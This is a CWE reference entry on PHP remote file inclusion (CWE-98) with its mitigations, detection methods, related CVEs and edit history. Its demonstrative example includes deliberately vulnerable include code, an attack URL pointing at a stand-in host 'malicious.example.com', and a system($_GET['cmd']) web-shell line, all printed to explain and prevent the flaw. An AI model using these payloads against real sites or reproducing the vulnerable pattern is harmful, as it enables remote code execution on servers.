---
_id: "CWE-98"
title: "Improper Control of Filename for Include/Require Statement in PHP Program ('PHP Remote File Inclusion')"
related:
  - "[[CWE-706|Use of Incorrectly-Resolved Name or Reference]]"
  - "[[CWE-829|Inclusion of Functionality from Untrusted Control Sphere]]"
  - "[[CWE-94|Improper Control of Generation of Code ('Code Injection')]]"
  - "[[CWE-426|Untrusted Search Path]]"
abstraction: "Variant"
structure: "Simple"
status: "Draft"
likelihood_of_exploit: "High"
affected_resources: "File or Directory"
taxonomy_mappings:
  -
    taxonomy_name: "PLOVER"
    entry_name: "PHP File Include"
  -
    taxonomy_name: "OWASP Top Ten 2007"
    entry_id: "A3"
    entry_name: "Malicious File Execution"
    mapping_fit: "CWE More Specific"
  -
    taxonomy_name: "WASC"
    entry_id: "5"
    entry_name: "Remote File Inclusion"
related_attack_patterns:
  capec_id: "193"
references:
  - "[[REF-185|Testing for Path Traversal (OWASP-AZ-001)]]"
  - "[[REF-76|Least Privilege]]"
  - "[[REF-951|A Study in Scarlet]]"
  - "[[REF-952|Suhosin]]"
  - "[[REF-953|Top 25 Series - Rank 13 - PHP File Inclusion]]"
  - "[[REF-1481|D3FEND: Application Layer Firewall]]"
  - "[[REF-1482|D3FEND: D3-TL Trusted Library]]"
---

## Description

The PHP application receives input from an upstream component, but it does not restrict or incorrectly restricts the input before its usage in "require," "include," or similar functions.

## Extended Description

In certain versions and configurations of PHP, this can allow an attacker to specify a URL to a remote location from which the product will obtain the code to execute. In other cases in association with path traversal, the attacker can specify a local file that may contain executable statements that can be parsed by PHP.

## Alternate Terms

- **Term:** Remote file include

- **Term:** RFI
  The Remote File Inclusion (RFI) acronym is often used by vulnerability researchers.

- **Term:** Local file inclusion
  This term is frequently used in cases in which remote download is disabled, or when the first part of the filename is not under the attacker's control, which forces use of relative path traversal (CWE-23) attack techniques to access files that may contain previously-injected PHP code, such as web access logs.

## Common Consequences

- **Impact:** Execute Unauthorized Code or Commands
  **Scope:** Integrity, Confidentiality, Availability
  The attacker may be able to specify arbitrary code to be executed from a remote location. Alternatively, it may be possible to use normal program behavior to insert php code into files on the local machine which can then be included and force the code to execute since php ignores everything in the file except for the content between php specifiers.

## Detection Methods

- **Method:** Manual Analysis
  Manual white-box analysis can be very effective for finding this issue, since there is typically a relatively small number of include or require statements in each program.
  **Effectiveness:** High

- **Method:** Automated Static Analysis
  The external control or influence of filenames can often be detected using automated static analysis that models data flow within the product.

  Automated static analysis might not be able to recognize when proper input validation is being performed, leading to false positives - i.e., warnings that do not have any security consequences or require any code changes. If the program uses a customized input validation library, then some tools may allow the analyst to create custom signatures to detect usage of those routines.

## Potential Mitigations

- **Phase:** Architecture and Design
  Use a vetted library or framework that does not allow this weakness to occur or provides constructs that make this weakness easier to avoid [REF-1482].

- **Phase:** Architecture and Design
  When the set of acceptable objects, such as filenames or URLs, is limited or known, create a mapping from a set of fixed input values (such as numeric IDs) to the actual filenames or URLs, and reject all other inputs.

  For example, ID 1 could map to "inbox.txt" and ID 2 could map to "profile.txt". Features such as the ESAPI AccessReferenceMap [REF-185] provide this capability.

- **Phase:** Architecture and Design
  For any security checks that are performed on the client side, ensure that these checks are duplicated on the server side, in order to avoid CWE-602. Attackers can bypass the client-side checks by modifying values after the checks have been performed, or by changing the client to remove the client-side checks entirely. Then, these modified values would be submitted to the server.

- **Phase:** Architecture and Design, Operation
  Run the code in a "jail" or similar sandbox environment that enforces strict boundaries between the process and the operating system. This may effectively restrict which files can be accessed in a particular directory or which commands can be executed by the software.

  OS-level examples include the Unix chroot jail, AppArmor, and SELinux. In general, managed code may provide some protection. For example, java.io.FilePermission in the Java SecurityManager allows the software to specify restrictions on file operations.

  This may not be a feasible solution, and it only limits the impact to the operating system; the rest of the application may still be subject to compromise.

  Be careful to avoid CWE-243 and other weaknesses related to jails.
  **Effectiveness:** Limited
  **Effectiveness Notes:** The effectiveness of this mitigation depends on the prevention capabilities of the specific sandbox or jail being used and might only help to reduce the scope of an attack, such as restricting the attacker to certain system calls or limiting the portion of the file system that can be accessed.

- **Phase:** Architecture and Design, Operation
  Run your code using the lowest privileges that are required to accomplish the necessary tasks [REF-76]. If possible, create isolated accounts with limited privileges that are only used for a single task. That way, a successful attack will not immediately give the attacker access to the rest of the software or its environment. For example, database applications rarely need to run as the database administrator, especially in day-to-day operations.

- **Phase:** Implementation
  Assume all input is malicious. Use an "accept known good" input validation strategy, i.e., use a list of acceptable inputs that strictly conform to specifications. Reject any input that does not strictly conform to specifications, or transform it into something that does.

  When performing input validation, consider all potentially relevant properties, including length, type of input, the full range of acceptable values, missing or extra inputs, syntax, consistency across related fields, and conformance to business rules. As an example of business rule logic, "boat" may be syntactically valid because it only contains alphanumeric characters, but it is not valid if the input is only expected to contain colors such as "red" or "blue."

  Do not rely exclusively on looking for malicious or malformed inputs.  This is likely to miss at least one undesirable input, especially if the code's environment changes. This can give attackers enough room to bypass the intended validation. However, denylists can be useful for detecting potential attacks or determining which inputs are so malformed that they should be rejected outright.

  When validating filenames, use stringent lists that limit the character set to be used. If feasible, only allow a single "." character in the filename to avoid weaknesses such as CWE-23, and exclude directory separators such as "/" to avoid CWE-36. Use a list of allowable file extensions, which will help to avoid CWE-434.

  Do not rely exclusively on a filtering mechanism that removes potentially dangerous characters. This is equivalent to a denylist, which may be incomplete (CWE-184). For example, filtering "/" is insufficient protection if the filesystem also supports the use of "\" as a directory separator. Another possible error could occur when the filtering is applied in a way that still produces dangerous data (CWE-182). For example, if "../" sequences are removed from the ".../...//" string in a sequential fashion, two instances of "../" would be removed from the original string, but the remaining characters would still form the "../" string.
  **Effectiveness:** High

- **Phase:** Architecture and Design, Operation
  Store library, include, and utility files outside of the web document root, if possible. Otherwise, store them in a separate directory and use the web server's access control capabilities to prevent attackers from directly requesting them. One common practice is to define a fixed constant in each calling program, then check for the existence of the constant in the library/include file; if the constant does not exist, then the file was directly requested, and it can exit immediately.

  This significantly reduces the chance of an attacker being able to bypass any protection mechanisms that are in the base program but not in the include files. It will also reduce the attack surface.

- **Phase:** Architecture and Design, Implementation
  Understand all the potential areas where untrusted inputs can enter your software: parameters or arguments, cookies, anything read from the network, environment variables, reverse DNS lookups, query results, request headers, URL components, e-mail, files, filenames, databases, and any external systems that provide data to the application. Remember that such inputs may be obtained indirectly through API calls.

  Many file inclusion problems occur because the programmer assumed that certain inputs could not be modified, especially for cookies and URL components.

- **Phase:** Operation
  Use an application firewall that can detect attacks against this weakness. It can be beneficial in cases in which the code cannot be fixed (because it is controlled by a third party), as an emergency prevention measure while more comprehensive software assurance measures are applied, or to provide defense in depth [REF-1481].
  **Effectiveness:** Moderate
  **Effectiveness Notes:** An application firewall might not cover all possible input vectors. In addition, attack techniques might be available to bypass the protection mechanism, such as using malformed inputs that can still be processed by the component that receives those inputs. Depending on functionality, an application firewall might inadvertently reject or modify legitimate requests. Finally, some manual effort may be required for customization.

- **Phase:** Operation, Implementation
  Develop and run your code in the most recent versions of PHP available, preferably PHP 6 or later. Many of the highly risky features in earlier PHP interpreters have been removed, restricted, or disabled by default.

- **Phase:** Operation, Implementation
  When using PHP, configure the application so that it does not use register_globals. During implementation, develop the application so that it does not rely on this feature, but be wary of implementing a register_globals emulation that is subject to weaknesses such as CWE-95, CWE-621, and similar issues.

  Often, programmers do not protect direct access to files intended only to be included by core programs. These include files may assume that critical variables have already been initialized by the calling program. As a result, the use of register_globals combined with the ability to directly access the include file may allow attackers to conduct file inclusion attacks. This remains an extremely common pattern as of 2009.

- **Phase:** Operation
  Set allow_url_fopen to false, which limits the ability to include files from remote locations.
  **Effectiveness:** High
  **Effectiveness Notes:** Be aware that some versions of PHP will still accept ftp:// and other URI schemes. In addition, this setting does not protect the code from path traversal attacks (CWE-22), which are frequently successful against the same vulnerable code that allows remote file inclusion.

## Relationships

- **Nature:** ChildOf
  **Target:** [[CWE-706|Use of Incorrectly-Resolved Name or Reference]]
  **View:** [[CWE-1000|Research Concepts]]

- **Nature:** ChildOf
  **Target:** [[CWE-829|Inclusion of Functionality from Untrusted Control Sphere]]
  **View:** [[CWE-1000|Research Concepts]]
  **Ordinal:** Primary

- **Nature:** CanPrecede
  **Target:** [[CWE-94|Improper Control of Generation of Code ('Code Injection')]]
  **View:** [[CWE-1000|Research Concepts]]

- **Nature:** CanAlsoBe
  **Target:** [[CWE-426|Untrusted Search Path]]
  **View:** [[CWE-1000|Research Concepts]]

## Modes Of Introduction

- **Phase:** Implementation
  REALIZATION: This weakness is caused during implementation of an architectural security tactic.

## Applicable Platforms

### Languages

- Name: PHP Often prevalence

### Technologies

- Class: Web Based Undetermined prevalence
- Name: Web Server Undetermined prevalence

## Demonstrative Examples

### Example 1

The following code, victim.php, attempts to include a function contained in a separate PHP page on the server. It builds the path to the file by using the supplied 'module_name' parameter and appending the string '/function.php' to it.

**Example Code (Bad, PHP):**

```text
$dir = $_GET['module_name'];
include($dir . "/function.php");
```

**Example Code (Attack):**

```text
victim.php?module_name=http://malicious.example.com
```

**Example Code (Bad, PHP):**

```text
system($_GET['cmd']);
```

**Example Code (Attack):**

```text
victim.php?module_name=http://malicious.example.com&cmd=/bin/ls%20-l
```

**Example Code (Attack):**

```text
/bin/ls -l
```

The problem with the above code is that the value of $dir is not restricted in any way, and a malicious user could manipulate the 'module_name' parameter to force inclusion of an unanticipated file. For example, an attacker could request the above PHP page (example.php) with a 'module_name' of "http://malicious.example.com" by using the following request string:

Upon receiving this request, the code would set 'module_name' to the value "http://malicious.example.com" and would attempt to include http://malicious.example.com/function.php, along with any malicious code it contains.

For the sake of this example, assume that the malicious version of function.php looks like the following:

An attacker could now go a step further in our example and provide a request string as follows:

The code will attempt to include the malicious function.php file from the remote site. In turn, this file executes the command specified in the 'cmd' parameter from the query string. The end result is an attempt by tvictim.php to execute the potentially malicious command, in this case:

Note that the above PHP example can be mitigated by setting allow_url_fopen to false, although this will not fully protect the code. See potential mitigations.

## Observed Examples

- **Reference:** CVE-2004-0285
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2004-0285

- **Reference:** CVE-2004-0030
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2004-0030

- **Reference:** CVE-2004-0068
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2004-0068

- **Reference:** CVE-2005-2157
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-2157

- **Reference:** CVE-2005-2162
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-2162

- **Reference:** CVE-2005-2198
  Modification of assumed-immutable configuration variable in include file allows file inclusion via direct request.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-2198

- **Reference:** CVE-2004-0128
  Modification of assumed-immutable variable in configuration script leads to file inclusion.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2004-0128

- **Reference:** CVE-2005-1864
  PHP file inclusion.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1864

- **Reference:** CVE-2005-1869
  PHP file inclusion.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1869

- **Reference:** CVE-2005-1870
  PHP file inclusion.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1870

- **Reference:** CVE-2005-2154
  PHP local file inclusion.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-2154

- **Reference:** CVE-2002-1704
  PHP remote file include.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2002-1704

- **Reference:** CVE-2002-1707
  PHP remote file include.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2002-1707

- **Reference:** CVE-2005-1964
  PHP remote file include.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1964

- **Reference:** CVE-2005-1681
  PHP remote file include.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1681

- **Reference:** CVE-2005-2086
  PHP remote file include.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-2086

- **Reference:** CVE-2004-0127
  Directory traversal vulnerability in PHP include statement.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2004-0127

- **Reference:** CVE-2005-1971
  Directory traversal vulnerability in PHP include statement.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-1971

- **Reference:** CVE-2005-3335
  PHP file inclusion issue, both remote and local; local include uses ".." and "%00" characters as a manipulation, but many remote file inclusion issues probably have this vector.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2005-3335

- **Reference:** CVE-2009-1936
  chain: library file sends a redirect if it is directly requested but continues to execute, allowing remote file inclusion and path traversal.
  **Link:** https://www.cve.org/CVERecord?id=CVE-2009-1936

## Weakness Ordinalities

- Primary

## Memberships

- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-1019|Validate Inputs]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-1347|OWASP Top Ten 2021 Category A03:2021 - Injection]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-1416|Comprehensive Categorization: Resource Lifecycle Management]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-1440|OWASP Top Ten 2025 Category A05:2025 - Injection]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-714|OWASP Top Ten 2007 Category A3 - Malicious File Execution]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-727|OWASP Top Ten 2004 Category A6 - Injection Flaws]]
- **Nature:** MemberOf **Type:** Category **Target:** [[CWE-802|2010 Top 25 - Risky Resource Management]]

## Vulnerability Mapping Notes

**Usage:** Allowed

**Reason:** Acceptable-Use

**Rationale:** This CWE entry is at the Variant level of abstraction, which is a preferred level of abstraction for mapping to the root causes of vulnerabilities.

**Comments:** Carefully read both the name and description to ensure that this mapping is an appropriate fit. Do not try to 'force' a mapping to a lower-level Base/Variant simply to comply with this preferred level of abstraction.

## Related Attack Patterns

- CAPEC-193

## References

- [[REF-185|Testing for Path Traversal (OWASP-AZ-001)]] — by OWASP — http://www.owasp.org/index.php/Testing_for_Path_Traversal_(OWASP-AZ-001)
- [[REF-76|Least Privilege]] — by Sean Barnum, Michael Gegick — https://web.archive.org/web/20211209014121/https://www.cisa.gov/uscert/bsi/articles/knowledge/principles/least-privilege — (URL validated: 2023-04-07)
- [[REF-951|A Study in Scarlet]] — by Shaun Clowes — https://www.cgisecurity.com/lib/studyinscarlet.txt — (URL validated: 2025-07-29)
- [[REF-952|Suhosin]] — by Stefan Esser — http://www.hardened-php.net/suhosin/
- [[REF-953|Top 25 Series - Rank 13 - PHP File Inclusion]] — by Johannes Ullrich — https://www.sans.org/blog/top-25-series-rank-13-php-file-inclusion/ — (URL validated: 2023-04-07)
- [[REF-1481|D3FEND: Application Layer Firewall]] — by D3FEND — https://d3fend.mitre.org/dao/artifact/d3f:ApplicationLayerFirewall/ — (URL validated: 2025-09-06)
- [[REF-1482|D3FEND: D3-TL Trusted Library]] — by D3FEND — https://d3fend.mitre.org/technique/d3f:TrustedLibrary/ — (URL validated: 2025-09-06)

## Notes

- **Relationship:** This is frequently a functional consequence of other weaknesses. It is usually multi-factor with other factors (e.g. MAID), although not all inclusion bugs involve assumed-immutable data. Direct request weaknesses frequently play a role.

Can overlap directory traversal in local inclusion problems.

## Content History

### Submissions

- 2006-07-19 — PLOVER (Draft 3, 2006-07-19)

### Modifications

- 2008-07-01 — Eric Dalci — Cigital: updated Time_of_Introduction
- 2008-09-08 — CWE Content Team — MITRE: updated Relationships, Relationship_Notes, Research_Gaps, Taxonomy_Mappings
- 2009-01-12 — CWE Content Team — MITRE: updated Relationships
- 2009-03-10 — CWE Content Team — MITRE: updated Relationships
- 2009-05-27 — CWE Content Team — MITRE: updated Description, Name
- 2009-12-28 — CWE Content Team — MITRE: updated Alternate_Terms, Applicable_Platforms, Demonstrative_Examples, Likelihood_of_Exploit, Potential_Mitigations, Time_of_Introduction
- 2010-02-16 — CWE Content Team — MITRE: converted from Compound_Element to Weakness
- 2010-02-16 — CWE Content Team — MITRE: updated Alternate_Terms, Common_Consequences, Detection_Factors, Potential_Mitigations, References, Related_Attack_Patterns, Relationships, Taxonomy_Mappings, Type
- 2010-06-21 — CWE Content Team — MITRE: updated Potential_Mitigations, References
- 2010-09-27 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2010-12-13 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2011-06-27 — CWE Content Team — MITRE: updated Relationships
- 2012-10-30 — CWE Content Team — MITRE: updated Potential_Mitigations, References
- 2013-02-21 — CWE Content Team — MITRE: updated Alternate_Terms, Name, Observed_Examples
- 2017-01-19 — CWE Content Team — MITRE: updated Relationships
- 2017-11-08 — CWE Content Team — MITRE: updated Affected_Resources, Demonstrative_Examples, Likelihood_of_Exploit, Modes_of_Introduction, References, Relationships
- 2019-06-20 — CWE Content Team — MITRE: updated Type
- 2020-02-24 — CWE Content Team — MITRE: updated Potential_Mitigations, Relationships
- 2020-06-25 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2021-03-15 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2021-10-28 — CWE Content Team — MITRE: updated Relationships
- 2022-04-28 — CWE Content Team — MITRE: updated Research_Gaps
- 2022-10-13 — CWE Content Team — MITRE: updated References
- 2023-01-31 — CWE Content Team — MITRE: updated Description, Detection_Factors
- 2023-04-27 — CWE Content Team — MITRE: updated References, Relationships, Time_of_Introduction
- 2023-06-29 — CWE Content Team — MITRE: updated Mapping_Notes
- 2025-04-03 — CWE Content Team — MITRE (4.17, 2025-04-03): updated Demonstrative_Examples
- 2025-09-09 — CWE Content Team — MITRE (4.18, 2025-09-09): updated Potential_Mitigations, References
- 2025-12-11 — CWE Content Team — MITRE (4.19, 2025-12-11): updated Applicable_Platforms, Demonstrative_Examples, Relationships, Weakness_Ordinalities
